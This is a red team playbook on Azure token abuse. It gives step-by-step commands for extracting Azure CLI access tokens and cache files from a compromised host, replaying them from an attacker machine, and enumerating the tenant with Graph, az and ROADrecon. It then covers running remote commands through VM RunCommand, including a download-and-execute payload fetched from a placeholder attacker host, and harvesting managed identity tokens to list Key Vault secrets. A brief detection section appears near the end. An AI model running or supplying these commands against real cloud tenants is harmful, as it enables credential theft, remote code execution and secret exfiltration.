# Azure Token Abuse & Managed Identity – Red Team Playbook

This playbook demonstrates how a red team operator can abuse Azure authentication tokens from a compromised machine to enumerate Azure infrastructure and execute commands on cloud resources.

Scenario:

• Attacker compromises a Windows machine  
• Victim is logged into Azure (Azure CLI or Portal)  
• Attacker extracts authentication token  
• Token is reused from attacker machine  
• Azure infrastructure is enumerated  
• Commands executed on Azure VM using RunCommand  
• Managed Identity tokens abused from compromised VM

---

# MITRE ATT&CK Mapping

| Phase | Technique | ID |
|------|-----------|----|
Credential Access | Credentials from Password Stores | T1555 |
Credential Access | Access Token Manipulation | T1528 |
Defense Evasion | Use Alternate Authentication Material | T1550 |
Discovery | Cloud Infrastructure Discovery | T1580 |
Discovery | Cloud Service Discovery | T1526 |
Execution | Command and Scripting Interpreter | T1059 |
Execution | Remote Services | T1021 |
Collection | Data from Cloud Storage | T1530 |

---

# Attack Flow

Compromised Host → Extract Token → Pass Token → Enumerate Azure → Execute Remote Commands → Abuse Managed Identity

---

# Step 1 – Identify Azure Login on Compromised Host

Check if Azure CLI is installed and logged in.

```
az account show
```

If logged in you will see:

```
{
 "environmentName": "AzureCloud",
 "tenantId": "xxxx",
 "user": {
   "name": "user@company.com"
 }
}
```

---

# Step 2 – Locate Azure Token Cache

Azure CLI stores authentication tokens locally.

Windows location:

```
C:\Users\<USER>\.azure\
```

Important files:

```
accessTokens.json
azureProfile.json
msal_token_cache.json
```

List them using PowerShell.

```
dir $env:USERPROFILE\.azure
```

---

# Step 3 – Extract Access Token via Azure CLI

```
az account get-access-token
```

Extract token only.

```
$token = az account get-access-token --query accessToken -o tsv
```

Print token.

```
echo $token
```

---

# Step 4 – Extract Token from Cache File

```
$tokens = Get-Content "$env:USERPROFILE\.azure\accessTokens.json" | ConvertFrom-Json
$tokens.accessToken
```

Save token.

```
Set-Content token.txt $tokens.accessToken
```

Attacker copies token to attacker machine.

---

# Step 5 – Prepare Attacker Machine (Kali)

Install Azure CLI.

```
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
```

Verify.

```
az version
```

---

# Step 6 – Test Stolen Token

Store token.

```
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1Ni..."
```

Test token with Microsoft Graph.

```
curl https://graph.microsoft.com/v1.0/me \
-H "Authorization: Bearer $TOKEN"
```

If valid user information will be returned.

---

# Step 7 – Identify Tenant Information

```
curl https://graph.microsoft.com/v1.0/organization \
-H "Authorization: Bearer $TOKEN"
```

Collect:

• Tenant ID  
• Organization name  
• Domain  

---

# Step 8 – Enumerate Azure Subscriptions

```
az account list
```

Set subscription.

```
az account set --subscription <SUB_ID>
```

---

# Step 9 – Enumerate Resource Groups

```
az group list -o table
```

---

# Step 10 – Enumerate Virtual Machines

```
az vm list -o table
```

---

# Step 11 – Enumerate Role Assignments

Identify privilege level.

```
az role assignment list
```

Look for roles:

• Owner  
• Contributor  
• Reader  

---

# Step 12 – Install ROADrecon (Azure AD Enumeration)

Create Python virtual environment.

```
python3 -m venv azure-redteam
```

Activate environment.

```
source azure-redteam/bin/activate
```

Install tool.

```
pip install roadtools
```

---

# Step 13 – Collect Azure AD Data

```
roadrecon gather
```

Database generated.

```
roadrecon.db
```

---

# Step 14 – Launch ROADrecon GUI

```
roadrecon gui -d roadrecon.db
```

Open browser.

```
http://127.0.0.1:5000
```

Analyze:

• Users  
• Groups  
• Service Principals  
• Role assignments  

---

# Step 15 – Remote Command Execution on Azure VM

If attacker has **Contributor role**, Azure allows execution of commands using RunCommand.

List VMs.

```
az vm list -o table
```

Execute command.

```
az vm run-command invoke \
--resource-group <RG_NAME> \
--name <VM_NAME> \
--command-id RunPowerShellScript \
--scripts "whoami"
```

Example reverse shell.

```
az vm run-command invoke \
--resource-group <RG_NAME> \
--name <VM_NAME> \
--command-id RunPowerShellScript \
--scripts "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/beacon.ps1')"
```

---

# Step 16 – Managed Identity Abuse

If the compromised VM has **Managed Identity enabled**, attackers can request tokens from the metadata service.

Check metadata service.

```
curl -H Metadata:true \
"http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

---

# Step 17 – Request Managed Identity Token

```
curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

Extract token.

```
TOKEN=$(curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
| jq -r '.access_token')
```

---

# Step 18 – Enumerate Azure Resources Using Managed Identity

```
curl https://management.azure.com/subscriptions?api-version=2021-01-01 \
-H "Authorization: Bearer $TOKEN"
```

---

# Step 19 – Enumerate Key Vault

```
curl https://management.azure.com/subscriptions/<SUB_ID>/providers/Microsoft.KeyVault/vaults?api-version=2021-10-01 \
-H "Authorization: Bearer $TOKEN"
```

---

# Step 20 – Extract Key Vault Secrets

Request vault token.

```
VAULT_TOKEN=$(curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" \
| jq -r '.access_token')
```

List secrets.

```
curl https://<VAULT_NAME>.vault.azure.net/secrets?api-version=7.3 \
-H "Authorization: Bearer $VAULT_TOKEN"
```

---

# Detection Opportunities

Defenders should monitor:

• Azure CLI usage from unusual IP addresses  
• Azure RunCommand activity  
• IMDS metadata token requests  
• Microsoft Graph enumeration  
• abnormal Key Vault access  

---

# Summary

A stolen Azure access token allows attackers to:

• authenticate without password or MFA  
• enumerate Azure infrastructure  
• execute commands on Azure VMs  
• abuse managed identities  
• extract secrets from Key Vault  